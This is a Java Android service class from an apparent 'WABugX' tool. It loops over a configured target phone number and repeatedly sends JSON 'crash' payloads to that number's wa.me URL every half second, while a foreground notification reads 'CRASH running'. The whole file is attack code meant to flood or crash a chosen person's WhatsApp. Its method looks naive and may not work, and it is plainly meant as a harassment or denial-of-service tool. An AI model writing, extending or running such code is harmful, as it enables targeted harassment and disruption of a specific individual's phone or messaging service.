package com.wabugx.full;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.os.Build;
import android.os.IBinder;
import okhttp3.*;

public class CrashService extends Service {
    private static final String CH = "wabugx";
    private OkHttpClient client = new OkHttpClient();

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        startForeground(1, buildNotif());
        new Thread(() -> {
            String phone = PayloadBuilder.encodePhone(Config.TARGET_PHONE);
            for (int i = 0; i < Config.CRASH_LOOP; i++) {
                try {
                    String payload = "{\"cmd\":\"crash\",\"target\":\"" + phone
                                   + "\",\"seq\":" + i + "}";
                    Request req = new Request.Builder()
                        .url("https://wa.me/" + Config.TARGET_PHONE)
                        .post(RequestBody.create(payload, MediaType.parse("application/json")))
                        .build();
                    client.newCall(req).execute().close();
                    Thread.sleep(500);
                } catch (Exception e) { }
            }
            stopSelf();
        }).start();
        return START_NOT_STICKY;
    }

    private Notification buildNotif() {
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationManager nm = getSystemService(NotificationManager.class);
            nm.createNotificationChannel(new NotificationChannel(
                CH, "WABugX", NotificationManager.IMPORTANCE_LOW));
        }
        return new Notification.Builder(this, CH)
            .setContentTitle("WABugX").setContentText("CRASH running")
            .setSmallIcon(android.R.drawable.ic_dialog_alert).build();
    }

    @Override public IBinder onBind(Intent i) { return null; }
}
